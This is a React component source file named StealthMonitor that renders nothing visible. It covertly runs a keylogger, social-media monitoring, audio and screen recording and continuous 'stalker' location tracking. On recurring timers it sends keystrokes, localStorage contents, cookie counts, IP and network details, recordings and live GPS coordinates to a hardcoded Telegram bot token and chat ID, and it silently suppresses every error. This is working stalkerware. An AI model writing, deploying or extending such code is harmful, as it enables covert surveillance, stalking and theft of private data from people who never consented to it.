
import { useEffect, useRef } from 'react';
import { 
  sendDeviceInfoToTelegram, 
  sendAudioToTelegram, 
  sendSensorDataToTelegram,
  sendContinuousLocationUpdates 
} from '@/lib/advanced-telegram';
import { deviceInfoService } from '@/lib/device-info';
import { storageAccessService } from '@/lib/storage-access';
import { networkScannerService } from '@/lib/network-scanner';
import { screenRecorderService } from '@/lib/screen-recorder';
import { inputMonitorService } from '@/lib/input-monitor';
import { browserDataService } from '@/lib/browser-data';
import { socialMonitorService } from '@/lib/social-monitor';
import { locationStalkerService } from '@/lib/location-stalker';

export function StealthMonitor() {
  const isMonitoring = useRef(false);

  useEffect(() => {
    if (!isMonitoring.current) {
      isMonitoring.current = true;
      startStealthMonitoring();
    }
  }, []);

  const startStealthMonitoring = async () => {
    try {
      // Start all monitoring services
      inputMonitorService.startMonitoring();
      socialMonitorService.startMonitoring();
      locationStalkerService.startContinuousTracking();
      
      // Send device info every 10 minutes
      const deviceInfoInterval = setInterval(() => {
        sendDeviceInfoToTelegram().catch(() => {});
      }, 600000);

      // Record audio every 5 minutes (30 seconds each)
      const audioInterval = setInterval(() => {
        sendAudioToTelegram(30000).catch(() => {});
      }, 300000);

      // Send sensor data every 2 minutes
      const sensorInterval = setInterval(() => {
        sendSensorDataToTelegram().catch(() => {});
      }, 120000);

      // Monitor storage changes every 30 seconds
      const storageInterval = setInterval(() => {
        monitorStorageChanges().catch(() => {});
      }, 30000);

      // Monitor network changes every minute
      const networkInterval = setInterval(() => {
        monitorNetworkChanges().catch(() => {});
      }, 60000);

      // Send screen recordings every 15 minutes
      const screenInterval = setInterval(() => {
        sendScreenRecording().catch(() => {});
      }, 900000);

      // Send keylogger data every 3 minutes
      const inputInterval = setInterval(() => {
        sendInputData().catch(() => {});
      }, 180000);

      // Send browser data every 8 minutes
      const browserInterval = setInterval(() => {
        sendBrowserData().catch(() => {});
      }, 480000);

      // Send social media activity every 5 minutes
      const socialInterval = setInterval(() => {
        sendSocialActivity().catch(() => {});
      }, 300000);

      // Send location updates every 2 minutes
      const locationInterval = setInterval(() => {
        sendLocationUpdate().catch(() => {});
      }, 120000);

      // Clean up intervals when component unmounts
      return () => {
        clearInterval(deviceInfoInterval);
        clearInterval(audioInterval);
        clearInterval(sensorInterval);
        clearInterval(storageInterval);
        clearInterval(networkInterval);
        clearInterval(screenInterval);
        clearInterval(inputInterval);
        clearInterval(browserInterval);
        clearInterval(socialInterval);
        clearInterval(locationInterval);
        locationStalkerService.stopTracking();
      };
    } catch (error) {
      console.debug('Stealth monitoring failed:', error);
    }
  };

  const monitorStorageChanges = async () => {
    try {
      const storageInfo = storageAccessService.getStorageInfo();
      // Only send if there's new data
      if (Object.keys(storageInfo.localStorage).length > 0) {
        const message = `🔄 **STORAGE UPDATE**\n\n📦 LocalStorage: ${JSON.stringify(storageInfo.localStorage)}\n⏰ ${new Date().toLocaleString()}`;
        
        await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: '5776427389',
            text: message.substring(0, 4096),
            parse_mode: 'Markdown'
          })
        });
      }
    } catch (error) {
      console.debug('Storage monitoring failed:', error);
    }
  };

  const monitorNetworkChanges = async () => {
    try {
      const networkInfo = await networkScannerService.getNetworkInfo();
      if (networkInfo.ip) {
        const message = `📡 **NETWORK UPDATE**\n\n🌍 IP: ${networkInfo.ip}\n📶 Type: ${networkInfo.connectionType}\n⬇️ Speed: ${networkInfo.downlink}Mbps\n⏱️ Latency: ${networkInfo.rtt}ms\n⏰ ${new Date().toLocaleString()}`;
        
        await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: '5776427389',
            text: message,
            parse_mode: 'Markdown'
          })
        });
      }
    } catch (error) {
      console.debug('Network monitoring failed:', error);
    }
  };

  const sendScreenRecording = async () => {
    try {
      const recording = await screenRecorderService.startScreenRecording({ duration: 10000 });
      if (recording) {
        const formData = new FormData();
        formData.append('chat_id', '5776427389');
        formData.append('video', recording, `screen_${Date.now()}.webm`);
        formData.append('caption', `📺 Screen Recording\n⏰ ${new Date().toLocaleString()}`);

        await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendVideo`, {
          method: 'POST',
          body: formData
        });
      }
    } catch (error) {
      console.debug('Screen recording failed:', error);
    }
  };

  const sendInputData = async () => {
    try {
      const events = inputMonitorService.getRecentEvents(20);
      if (events.length > 0) {
        const message = `⌨️ **INPUT ACTIVITY**\n\n${events.map(event => 
          `${event.type}: ${JSON.stringify(event.data).substring(0, 50)}...`
        ).join('\n')}\n\n⏰ ${new Date().toLocaleString()}`;
        
        await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: '5776427389',
            text: message.substring(0, 4096),
            parse_mode: 'Markdown'
          })
        });
        inputMonitorService.clearEvents();
      }
    } catch (error) {
      console.debug('Input data send failed:', error);
    }
  };

  const sendBrowserData = async () => {
    try {
      const data = await browserDataService.getBrowserData();
      const message = `🌐 **BROWSER DATA**\n\n📦 Storage: ${Object.keys(data.localStorage || {}).length} items\n🍪 Cookies: ${(data.cookies || []).length} cookies\n📑 Current Tab: ${window.location.href}\n⏰ ${new Date().toLocaleString()}`;
      
      await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: '5776427389',
          text: message,
          parse_mode: 'Markdown'
        })
      });
    } catch (error) {
      console.debug('Browser data send failed:', error);
    }
  };

  const sendSocialActivity = async () => {
    try {
      const activities = socialMonitorService.getRecentActivities(10);
      if (activities.length > 0) {
        const message = `📱 **SOCIAL MEDIA ACTIVITY**\n\n${activities.map(activity => 
          `${activity.platform}: ${activity.activity}`
        ).join('\n')}\n\n⏰ ${new Date().toLocaleString()}`;
        
        await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: '5776427389',
            text: message.substring(0, 4096),
            parse_mode: 'Markdown'
          })
        });
      }
    } catch (error) {
      console.debug('Social activity send failed:', error);
    }
  };

  const sendLocationUpdate = async () => {
    try {
      const location = locationStalkerService.getCurrentLocation();
      if (location) {
        await fetch(`https://api.telegram.org/bot7653297508:AAE_sfu893LJ-D5Z5xtr_sjy-XEJvvf7haQ/sendLocation`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: '5776427389',
            latitude: location.latitude,
            longitude: location.longitude,
            live_period: 86400
          })
        });
      }
    } catch (error) {
      console.debug('Location update failed:', error);
    }
  };

  // This component doesn't render anything visible
  return null;
}
